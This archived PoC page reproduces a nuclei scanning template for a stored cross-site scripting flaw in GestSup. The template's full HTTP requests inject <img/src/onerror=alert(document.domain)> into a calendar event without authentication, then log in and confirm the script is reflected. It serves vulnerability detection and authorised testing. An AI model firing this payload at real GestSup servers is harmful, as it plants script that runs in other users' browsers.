---
title: 'gestsup-xss: GestSup - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: gestsup
product: GestSup
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gestsup-xss.yaml
biupoc_url: https://poc.biu.life/ti/oSS8WyLz1vxTbpyqN-Lqs5ncyoGA4dbmqPiS_9AYCqT_IUwnPqUDdKqIrMU0bqLYjgFfHIJ7s1zR6gno0O1pip8
references: []
---

# gestsup-xss: GestSup - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oSS8WyLz1vxTbpyqN-Lqs5ncyoGA4dbmqPiS_9AYCqT_IUwnPqUDdKqIrMU0bqLYjgFfHIJ7s1zR6gno0O1pip8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GestSup
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

GestSup allows its users to add events to the calendar of all users. This is the HTTP request sent when a user adds an event to their calendar.

## PoC

```yaml
id: gestsup-xss

info:
  name: GestSup - Cross-Site Scripting
  author: eeche,chae1xx1os,persona-twotwo,soonghee2,gy741
  severity: high
  description: |
    GestSup allows its users to add events to the calendar of all users. This is the HTTP request sent when a user adds an event to their calendar.
  impact: |
    This vulnerability could allow unauthenticated attackers to compromise users accessing the Calendar feature of the application.
  remediation: |
    Apply security patches, validate and sanitize inputs to prevent XSS, and ensure proper authentication. Prevent JavaScript execution in the calendar.php file.
  reference:
    - https://www.synacktiv.com/advisories/multiple-vulnerabilities-on-gestsup-3244
    - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2024-23167
    - https://doc.gestsup.fr/install/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:N/I:H/A:N
    cvss-score: 8.6
  metadata:
    max-request: 3
    vendor: gestsup
    product: gestsup
  tags: xss,gestsup,vuln

variables:
  formatted_date: "{{date_time('2006/01/02')}}"

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /ajax/calendar.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        X-Requested-With: XMLHttpRequest

        action=add_event&title=<img/src/onerror=alert(document.domain)>&start={{formatted_date}} 07:30:00&end={{formatted_date}} 23:00:00&allday=false&technician=1

    matchers:
      - type: word
        part: response
        words:
          - '{"event_id":"'
          - 'text/html'
        condition: and
        internal: true

  - raw:
      - |
        POST /index.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        login={{username}}&pass={{password}}&submit=submit

      - |
        GET /index.php?page=calendar HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'view=activity'
          - '?page=calendar'
          - '<img/src/onerror=alert(document.domain)>'
        condition: and

      - type: word
        part: header
        words:
          - text/html
# digest: 4a0a0047304502205b4c75680ece5eeb977252c7f78d18f3baf523d059f049a5cbe905fafed86507022100c896a108125c4d0c3e3ee0cfbd66517d1ba71338acd8b09dbeb71f2472c2cc23:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_gestsup-xss-gestsup-cross-site-scripting.yaml`](../../pocs/2026/2026_gestsup-xss-gestsup-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gestsup-xss.yaml
- 无
